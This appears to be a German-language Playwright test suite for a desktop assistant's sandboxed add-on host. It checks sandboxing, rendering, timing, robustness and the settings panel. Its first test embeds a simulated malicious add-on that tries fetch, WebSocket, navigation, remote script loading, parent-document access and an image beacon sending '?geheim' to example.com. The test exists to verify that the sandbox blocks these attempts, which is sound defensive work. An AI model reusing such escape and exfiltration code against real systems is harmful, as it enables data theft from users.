"""Add-ons mit einem echten Browser: Der Wirt (web/addon.html) sperrt alles ab, die mitgelieferten spielen durch, und ein Add-on in einer Endlosschleife kostet nur seinen eigenen Prozess."""
import json
import sys
import time
from pathlib import Path

from types import SimpleNamespace as N

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent))
from morph.addon_host import addons as ad  # noqa: E402
from test_addons import bis, halter  # noqa: E402,F401

pytest.importorskip("playwright.sync_api")
KIND = [sys.executable, str(Path(__file__).parent / "addon_kind.py")]
SAGT = "<!doctype html><script>const an=m=>parent.postMessage({morphAddon:true,...m},'*');"


@pytest.fixture(scope="module")
def browser():
    from playwright.sync_api import sync_playwright
    with sync_playwright() as pw:
        try:
            b = pw.chromium.launch(args=["--use-angle=swiftshader", "--enable-unsafe-swiftshader"])
        except Exception as e:  # noqa: BLE001
            pytest.skip(f"kein Browser: {type(e).__name__}")
        yield b
        b.close()


class Wirt:
    def __init__(self, browser, html, dpr=1.0, ruhig=False):
        self.pg, self.zeilen, self.netz = browser.new_page(viewport={"width": 1000, "height": 700}, device_scale_factor=dpr, reduced_motion="reduce" if ruhig else "no-preference"), [], []
        self.pg.on("console", lambda n: self.zeilen.append(n.text))
        self.pg.on("request", lambda r: self.netz.append(getattr(r, "url", "?")))
        self.pg.set_content(ad.host_page())
        self.send(art="schirm", links=0, oben=0)
        self.send(art="lade", html=html)

    def send(self, **n): self.pg.evaluate("n => window.vonMorph(n)", n)
    def sagte(self, art): return [json.loads(z[6:]) for z in self.zeilen if z.startswith("ADDON:") and json.loads(z[6:]).get("art") == art]

    def bis(self, was, s=25):
        ende = time.monotonic() + s
        while time.monotonic() < ende:
            if w := was():
                return w
            self.pg.wait_for_timeout(30)
        raise AssertionError(self.zeilen[-8:])

    def zu(self): self.pg.close()


def test_kein_netz_kein_speicher_kein_blick_hinaus(browser):
    """Was ein böses Add-on versuchen könnte. Es meldet selbst, was ihm gelang."""
    w = Wirt(browser, SAGT + """(async () => { const g = []; try { await fetch('https://example.com/'); g.push('fetch'); } catch {} try { localStorage.setItem('a', 1); g.push('speicher'); } catch {} try { parent.document.body; g.push('wirt'); } catch {}
      try { top.location = 'https://example.com/'; } catch {} try { if (window.open('https://example.com/')) g.push('fenster'); } catch {} try { new WebSocket('wss://example.com/'); await new Promise(r => setTimeout(r, 100)); } catch {}
      const bild = new Image(); await new Promise(r => { bild.onload = () => { g.push('bild'); r(); }; bild.onerror = r; bild.src = 'https://example.com/a.png?geheim'; }); if (window.RTCPeerConnection || window.WebTransport) g.push('rtc');
      const s = document.createElement('script'); s.src = 'https://example.com/a.js'; await new Promise(r => { s.onload = () => { g.push('skript'); r(); }; s.onerror = r; document.head.append(s); }); console.log('ADDON:{"art":"pid","pid":1}'); an({ art: 'gruss' }); an({ art: 'fehler', text: 'gelang: ' + g.join() });
      location.href = 'https://example.com/?weg'; })();</script>""")
    assert w.bis(lambda: w.sagte("fehler"))[0]["text"] == "gelang: "
    w.pg.wait_for_timeout(300)
    assert not [u for u in w.netz if "example.com" in str(u)] or all("ERR" in z or "Content Security" in z or "sandbox" in z or not z.startswith("ADDON") for z in w.zeilen if "example.com" in z)
    assert not w.sagte("gruss") and w.pg.evaluate("document.title") == "Add-on"
    w.zu()


def test_der_wirt_rechnet_echte_pixel_in_die_seines_fensters_um(browser):
    w = Wirt(browser, SAGT + "addEventListener('message',e=>{if(['lage','los'].includes(e.data.art))console.log('BEKAM:'+JSON.stringify(e.data))});an({art:'bereit'})</script>", dpr=2.0)
    w.bis(lambda: w.sagte("bereit"))
    w.send(art="schirm", links=1920, oben=100)
    w.send(art="lage", figur={"x": 2120, "y": 300, "r": 72}, sprache="en", hell=True)
    w.send(art="los", daten={"fenster": [{"von": {"x": 1920, "y": 100, "w": 400, "h": 200}, "name": "x"}], "ende_s": 60, "leer": None})
    b = w.bis(lambda: len(l := [json.loads(z[6:]) for z in w.zeilen if z.startswith("BEKAM:")]) >= 2 and l)
    assert b[0] == {"art": "lage", "breite": 1000, "hoehe": 700, "figur": {"x": 100, "y": 100, "r": 36}, "ruhig": False, "sprache": "en", "hell": True, "ton": True}
    assert b[1]["daten"] == {"fenster": [{"von": {"x": 0, "y": 0, "w": 200, "h": 100}, "name": "x"}], "ende_s": 60, "leer": None}
    w.zu()


# Die Uhr stellt der Test: performance.now, die Bilder und alle Wecker laufen nur weiter, wenn er {zeit: ms} schickt. Danach sagt die Seite, wie viel auf ihren Flächen zu sehen ist und ob sie einen
# eigenen Hintergrund malt; ein Bild vom ganzen Fenster dauerte auf einem beschäftigten Rechner viel länger
UHR = """<!doctype html><script>{let T=0,nr=1e6,R=[],U=[];performance.now=()=>T;window.requestAnimationFrame=f=>{R.push([++nr,f]);return nr};window.cancelAnimationFrame=n=>{R=R.filter(r=>r[0]!==n)};
window.setTimeout=(f,ms=0)=>{U.push([++nr,T+Math.max(ms,0),f]);return nr};window.clearTimeout=n=>{U=U.filter(u=>u[0]!==n)};const c=document.createElement('canvas');c.width=100;c.height=70;const g=c.getContext('2d',{willReadFrequently:true});
addEventListener('message',e=>{const z=e.data&&e.data.zeit;if(typeof z!=='number')return;e.stopImmediatePropagation();while(T<z){T=Math.min(z,T+45);for(const u of U.filter(u=>u[1]<=T)){U=U.filter(x=>x!==u);u[2]()}const r=R;R=[];for(const[,f]of r)f(T)}
let n=0;for(const q of document.querySelectorAll('canvas')){if(q.width<2||+getComputedStyle(q).opacity<.01)continue;g.clearRect(0,0,100,70);g.drawImage(q,0,0,100,70);const d=g.getImageData(0,0,100,70).data;for(let i=3;i<d.length;i+=4)n+=d[i]>0}
console.log('SICHT:'+n+(document.documentElement.style.background?':grund':''))},true)}</script>"""
DATEN = {"fokus": [({"fenster": {"x": 100, "y": 80, "w": 500, "h": 400}, "ende_s": 6, "ganz_s": 6}, {})], "ordnerblick": [({"ordner": "Downloads", "eintraege": [{"nr": i, "name": f"r{i}.pdf", "art": "datei"} for i in range(40)], "gesamt": 40, "punkt": None}, {"markiert": [1, 2], "bewegt": [{"nr": 1, "ziel": "Rechnungen"}], "fertig": True})],
         "schwarzes-loch": [({"fenster": None, "name": "Analysis", "dateien": 40, "gelesen": 3, "seiten": 9}, {"gelesen": 40, "seiten": 300, "fertig": True})], "goldnaht": [({"was": w, "kennung": 7}, {}) for w in ("riss", "heilt")],
         "loesung": [({"wege": [{"name": "A", "ging": False}, {"name": "B", "ging": False}, {"name": "C", "ging": True}], "fenster": None}, {})], "arbeitsplatz": [({"fenster": [{"von": {"x": 9, "y": 9, "w": 300, "h": 200}, "nach": {"x": 400, "y": 200, "w": 300, "h": 200}, "name": "Notizen"}]}, {})],
         "reflex": [({"was": w, "name": "Lied auf YouTube", "kennung": 4711, "vorher_s": 9.2, "nachher_s": 1.1, "versuche": [0.2, 0.6, 1.0], "naht": w == "repariert", "stelle": 0.5}, {}) for w in ("gelernt", "angewendet", "gebrochen", "repariert")],
         "reflex-aurora": [({"was": w, "name": "Lied auf YouTube", "kennung": 4711, "stand": 2 if w == "lernt" else 3, "von": 3, "versuche": [0.2, 0.6, 1.0], **({"warum": "Schritt 2 von 3 ging nicht"} if w == "gebrochen" else {})}, {}) for w in ("lernt", "gelernt", "angewendet", "gebrochen", "repariert")]}


def bis_zeit(w, s) -> str:
    """Stellt die Uhr der Seite auf s Sekunden. "0": Es ist nichts zu sehen."""
    n = len(w.zeilen)
    w.pg.evaluate("t => frames[0].postMessage({ zeit: t }, '*')", s * 1000)
    return w.bis(lambda: next((z[6:] for z in w.zeilen[n:] if z.startswith("SICHT:")), None))


@pytest.mark.parametrize("id_", [a.id for a in ad.read_all()[0]])
@pytest.mark.parametrize("ruhig", [False, True])
def test_jedes_laeuft_mit_echten_daten_bis_fertig_und_verschwindet_auf_halt(browser, id_, ruhig):
    """Mit den Reglern auf dem höchsten Wert, denn so dauert es am längsten: Auch dann ist es fertig, bevor Morph es wegnimmt."""
    a = ad.read(ad.ROOT / id_)
    html = UHR + ad.page_of(str(a.folder / "index.html")).split(">", 1)[1]
    hart = ad.Addons._hard_limit(None, N(addon=a, is_demo=False)) or 40

    def neu(**was):
        w = Wirt(browser, html, ruhig=ruhig)
        w.bis(lambda: w.sagte("bereit"))
        w.send(art="lage", figur={"x": 800, "y": 400, "r": 60}, sprache="de", hell=ruhig, ton=False)
        w.send(art="regler", werte={r.id: 0 if r.id in ("angewendet", "ab") else len(r.values) - 1 for r in a.sliders})
        w.send(**was)
        return w
    for daten, dazu in DATEN[id_]:
        w = neu(art="los", daten=daten)
        assert bis_zeit(w, 0.4 if daten.get("was") == "angewendet" else 1.0) != "0"
        if dazu:
            w.send(art="neu", daten=dazu)
        t, sicht = 1.0, ""
        while not w.sagte("fertig") and t < hart:
            t += 0.5
            sicht = bis_zeit(w, t)
        assert w.sagte("fertig") and not w.sagte("fehler") and sicht == "0" and w.bis(lambda: w.sagte("lebt"))  # und nichts bleibt stehen
        w.zu()
    w = neu(art="probe")
    assert bis_zeit(w, 1.0) != "0"
    w.send(art="halt")
    assert bis_zeit(w, 1.2) == "0" and w.bis(lambda: w.sagte("fertig"))
    w.zu()


def test_keines_stolpert_ueber_fehlende_oder_unsinnige_daten(browser):
    for a in ad.read_all()[0]:
        html = UHR + ad.page_of(str(a.folder / "index.html")).split(">", 1)[1]
        for daten in ({}, {"fenster": None, "wege": "x", "versuche": [None, "a", 1e9], "kennung": "z", "name": 5, "was": "?", "eintraege": "x", "gesamt": "viele", "vorher_s": "a", "nachher_s": -1, "stelle": "b"}, {"fenster": [], "wege": [], "versuche": [], "eintraege": [], "gesamt": 0, "was": "gebrochen"},
                      {"fenster": {"x": 0, "y": 0, "w": 0, "h": 0}, "wege": [{"ging": True}], "ende_s": -5, "eintraege": [None, {"name": None, "nr": "a"}], "gesamt": 1e12, "was": "repariert", "versuche": [2, -1]}):
            w = Wirt(browser, html)
            w.bis(lambda: w.sagte("bereit"))
            w.send(art="los", daten=daten)  # sogar ohne "lage"
            w.send(art="neu", daten={**daten, "markiert": ["x", 1e9, None], "bewegt": [None, {"nr": -1}], "gelesen": "a"})
            for s in (0.5, 1.5, 4):
                bis_zeit(w, s)
            assert not w.sagte("fehler"), (a.id, daten, w.sagte("fehler"))
            w.zu()


def test_der_ordnerblick_zeigt_die_dateien_auch_solange_noch_nichts_gemeint_ist(browser):
    """Er sah in den Ordner, und Claude überlegt noch: Dann rollt die Liste durch, statt leer dazustehen."""
    w = Wirt(browser, UHR + ad.page_of(str(ad.ROOT / "ordnerblick" / "index.html")).split(">", 1)[1].replace("<script>// Ordnerblick", "<script>{const alt=CanvasRenderingContext2D.prototype.fillText;CanvasRenderingContext2D.prototype.fillText=function(s,...r){if(/\\.pdf$/.test(s))console.log('NAME:'+s);return alt.call(this,s,...r)}}</script><script>// Ordnerblick"))
    w.bis(lambda: w.sagte("bereit"))
    w.send(art="lage", figur={"x": 800, "y": 400, "r": 60}, sprache="de")
    w.send(art="los", daten=DATEN["ordnerblick"][0][0])
    bis_zeit(w, 1.0)
    assert any(z.startswith("NAME:r") for z in w.zeilen)
    w.zu()


def test_kommt_lange_nichts_malt_es_trotzdem_nie_seinen_hintergrund(browser):
    """Ohne Nachricht spielt sich ein Add-on nach einer Sekunde selbst vor, mit einem Grund über den ganzen Bildschirm. Im Wirt darf das nie geschehen, auch wenn der Rechner gerade langsam ist."""
    w = Wirt(browser, UHR + ad.page_of(str(ad.ROOT / "reflex" / "index.html")).split(">", 1)[1])
    w.bis(lambda: w.sagte("bereit"))
    assert bis_zeit(w, 5) == "0"
    w.zu()


def test_gelernt_klingt_nur_mit_ton(browser):
    for ton in (True, False):
        w = Wirt(browser, UHR + ad.page_of(str(ad.ROOT / "reflex" / "index.html")).split(">", 1)[1].replace("</body>", "<script>window.KLANG=()=>{console.log('KLANG');return null};</script></body>"))
        w.bis(lambda: w.sagte("bereit"))
        w.send(art="lage", figur={"x": 800, "y": 400, "r": 60}, sprache="de", ton=ton)
        w.send(art="regler", werte={"klang": 1})
        w.send(art="los", daten={"was": "gelernt", "name": "x", "versuche": [0.1, 1]})
        bis_zeit(w, 0.4)
        assert ("KLANG" in w.zeilen) is ton
        w.zu()


# -- Und die Bühne dazu ----------------------------------------------------------------------------------------------------------------------------------------
@pytest.fixture
def buehnenseite(browser):
    import buehne_im_browser
    b = buehne_im_browser.ImBrowser(browser, ruhig=True)
    yield b
    assert not b.fehler
    b.pg.close()


KOERPER = "() => { const f = document.getElementById('figur'), m = f.querySelector('dirigent-morph') || f.querySelector('dirigent-blob'); return (getComputedStyle(m).opacity === '0' ? 'weg ' : 'da ') + (m.state); }"


def test_bei_fokus_steht_die_finsternis_statt_der_figur_bis_man_ihn_braucht(buehnenseite):
    b = buehnenseite
    def koerper(): b.pg.wait_for_timeout(450); return b.pg.evaluate(KOERPER)
    b.send(art="zustand", zustand="idle")
    b.send(art="deckt", wie="unten")
    assert koerper() == "weg idle"
    for z in ("listening", "thinking", "speaking", "confirm", "error"):  # ruft man ihn, redet er oder fragt er etwas, ist er da
        b.send(art="zustand", zustand=z)
        assert koerper() == f"da {z}"
    b.send(art="zustand", zustand="idle")
    assert koerper() == "weg idle"
    b.send(art="deckt", wie="", s=0.15)
    assert koerper() == "da idle"
    b.send(art="zustand", zustand="speaking")
    b.send(art="deckt", wie="oben")  # unter dem schwarzen Loch ruht er: Redend ist er breiter und schaute hervor
    assert koerper() == "da idle"
    b.send(art="zustand", zustand="thinking")
    assert koerper() == "da idle"
    b.send(art="deckt", wie="")
    assert koerper() == "da thinking"


def test_das_sternchen_erscheint_neben_der_figur_und_ist_gleich_wieder_weg(buehnenseite):
    b, faden = buehnenseite, "() => { const c = document.getElementById('rx-faden'), d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let n = 0; for (let i = 3; i < d.length; i += 4) n += d[i] > 0; return n; }"
    b.send(art="sternchen")
    b.pg.wait_for_timeout(600)
    assert 40 < b.pg.evaluate(faden) < 1500
    b.pg.wait_for_timeout(1600)
    assert b.pg.evaluate(faden) == 0
    b.send(art="reflex", was="laeuft", titel="Als PDF sichern", meidet=None, spaet=300, worte={"laeuft": "Reflex", "stopp": "Stopp", "punkte": ""})
    pille = "() => document.getElementById('rx-pille').classList.contains('weg')"
    assert b.pg.evaluate(pille)  # zuerst nur das Sternchen
    b.pg.wait_for_timeout(700)
    assert not b.pg.evaluate(pille)  # dauert es, steht "Stopp" da
    b.send(art="reflex", was="ende", wie="fertig", gut=True, worte={})
    b.send(art="reflex", was="laeuft", titel="Kurz", meidet=None, spaet=300, worte={"laeuft": "Reflex", "stopp": "Stopp", "punkte": ""})
    b.send(art="reflex", was="ende", wie="fertig", gut=True, worte={})
    b.pg.wait_for_timeout(600)
    assert b.pg.evaluate(pille)  # ein kurzer Reflex zeigt nur das Sternchen


def test_die_buehne_sagt_die_halbe_kante_ihres_kastens(buehnenseite):
    b = buehnenseite
    b.send(art="wo", an=True, platz=False)
    b.pg.wait_for_timeout(300)
    assert [json.loads(z[3:]) for z in b.roh if z.startswith("WO:")][-1]["r"] == 60


def test_kommt_sie_zur_ruhe_sagt_sie_auch_ohne_add_on_wo(buehnenseite):
    """Daraus weiss Claude, was seine Figur verdeckt (screens.figure_text)."""
    b = buehnenseite
    n = len([z for z in b.roh if z.startswith("WO:")])
    b.send(art="flieg", x=500, y=300)
    for _ in range(40):  # auf einem vollen Rechner kommt sie erst nach Sekunden an
        b.pg.wait_for_timeout(250)
        neu = [json.loads(z[3:]) for z in b.roh if z.startswith("WO:")][n:]
        if da := any(abs(q["x"] - 500) < 200 and abs(q["y"] - 300) < 200 for q in neu):
            break
    assert da and len(neu) <= 4  # nur, wo sie ankam, nicht der ganze Weg


def test_eine_endlosschleife_kostet_nur_den_eigenen_prozess(halter, browser, monkeypatch):  # noqa: F811
    """Der ganze Weg mit echten Prozessen: Das eine hängt nach zwei Zehnteln, das andere spielt zu Ende."""
    h = halter
    # behind the test fence the user's folders are moved, and only this variable says where the browser is; a real add-on needs no such browser and does not get it
    monkeypatch.setattr(ad, "PASSED_ON", ad.PASSED_ON | {"DIRIGENT_BROWSER_ORT", "PLAYWRIGHT_BROWSERS_PATH"})
    h.a._command = KIND
    a = h.dazu("schleife", seite=SAGT + "setInterval(()=>an({art:'lebt'}),100);an({art:'bereit'});addEventListener('message',e=>{if(e.data.art==='los')setTimeout(()=>{for(;;);},200)})</script>", art="funktion", anlass="auf Zuruf", dauer_s=0)
    h.a.start(a)
    lauf = h.a.runs["schleife"]
    bis(lambda: lauf.state == "laeuft", 60)  # a browser of its own has to start first; on a laptop that took more than 20 s
    ende = time.monotonic() + 1.0
    while time.monotonic() < ende:
        h.takt(0.0)
        time.sleep(0.02)
    lauf._silent = 0.0
    t = time.monotonic()
    while "schleife" in h.a.runs and time.monotonic() - t < 9:  # hier läuft die Zeit wirklich mit
        h.takt(0.05)
        time.sleep(0.05)
    assert 3.0 < time.monotonic() - t < 7 and "keine Antwort" in h.a.state.broken(a)
    bis(lambda: lauf.process.poll() is not None, 3)
    gut = h.dazu("danach", seite=ad.page_of(str(ad.ROOT / "arbeitsplatz" / "index.html")), art="funktion", anlass="auf Zuruf", dauer_s=9)
    h.a.preview(gut)
    bis(lambda: h.takt(0.0) or "danach" not in h.a.runs, 25)
    assert not h.a.state.broken(gut)


def test_der_bereich_in_den_einstellungen(browser):
    """Der Bereich des Entwurfs, angebunden an unseren Kern: Kacheln mit Bild und Schalter, dahinter "Ansehen" und die Regler; geladen wird nur das Bild. Mit der gespielten App (beispiel.js)."""
    from test_app_seiten import seite
    pg = seite(browser, "einstellungen/addons", "leiste=system")
    tu = lambda: [n for n in pg.raus if n.get("was") == "addon"]  # noqa: E731
    pg.wait_for_timeout(500)
    assert pg.inner_text("h1") == "Add-ons" and pg.evaluate("[...document.querySelectorAll('.ao-name')].map(e=>e.textContent)") == ["Fokus", "Goldnaht", "Schwarzes Loch"] and pg.evaluate("document.querySelectorAll('h1').length") == 1
    assert pg.evaluate("[...document.querySelectorAll('.ao-bild img')].every(i=>i.complete&&i.naturalWidth===640)") and "Nach einem Fehler ausgeschaltet" in pg.inner_text(".ao-gesagt")
    pg.evaluate("document.querySelector('.ao-schalter').click()")
    pg.wait_for_timeout(100)
    assert tu()[-1] == {"art": "tu", "was": "addon", "id": "fokus", "tat": "aus", "regler": "", "wert": 0} and not pg.evaluate("document.querySelector('.ao-schalter').checked")
    pg.evaluate("[...document.querySelectorAll('.ao-tat')].find(k=>k.textContent==='Wieder einschalten').click()")
    pg.wait_for_timeout(150)
    assert tu()[-1]["tat"] == "an" and tu()[-1]["id"] == "goldnaht" and pg.evaluate("document.querySelectorAll('.ao-gesagt').length") == 0
    pg.evaluate("document.querySelector('.ao-schalter').click()")
    pg.wait_for_timeout(100)
    pg.evaluate("document.querySelector('.ao-name').click()")
    pg.wait_for_timeout(100)
    assert pg.inner_text(".ao-einzeln h1") == "Fokus" and pg.evaluate("document.querySelectorAll('.ao-einzeln .ao-segment').length") == 2
    pg.evaluate("document.querySelector('.ao-einzeln .ao-tat').click()")
    pg.evaluate("[...document.querySelectorAll('.ao-einzeln .ao-segment')][1].querySelectorAll('input')[2].click()")
    pg.wait_for_timeout(100)
    assert [(n["tat"], n["regler"], n["wert"]) for n in tu()[-2:]] == [("ansehen", "", 0), ("regler", "dauer", 2)]
    pg.evaluate("nachricht({art:'addons',laeuft:'fokus',liste:APP.state.addons})")
    pg.wait_for_timeout(500)
    assert pg.inner_text(".ao-einzeln .ao-tat") == "Stopp"
    pg.evaluate("document.querySelector('.ao-einzeln .ao-tat').click()")
    pg.wait_for_timeout(100)
    assert tu()[-1]["tat"] == "stopp"
    pg.evaluate("APP.goBack()")  # der Pfeil im Kopf des Fensters: zuerst zurück zur Liste
    pg.wait_for_timeout(100)
    assert pg.evaluate("document.querySelector('.ao-einzeln') === null") and pg.inner_text("h1") == "Add-ons"
    pg.evaluate("nachricht({art:'addons',liste:[{id:'neu',name:{de:'<b>Neu</b>'},satz:{de:'x'},an:false,geht:false,kaputt:false,bild:'',regler:[]}]})")
    pg.wait_for_timeout(100)
    assert pg.inner_text(".ao-name") == "<b>Neu</b>" and "Noch ohne Anlass" in pg.inner_text(".ao-satz")
    pg.evaluate("nachricht({art:'einstellungen',werte:{'addons.an':false}})")
    assert "ausgeschaltet" in pg.inner_text(".addons") and pg.evaluate("document.querySelectorAll('.ao-kachel').length") == 0 and not pg.fehler
    pg.evaluate("nachricht({art:'einstellungen',werte:{'addons.an':true}})")
    pg.wait_for_timeout(100)
    assert pg.evaluate("document.querySelectorAll('.ao-kachel').length") == 1
    pg.close()
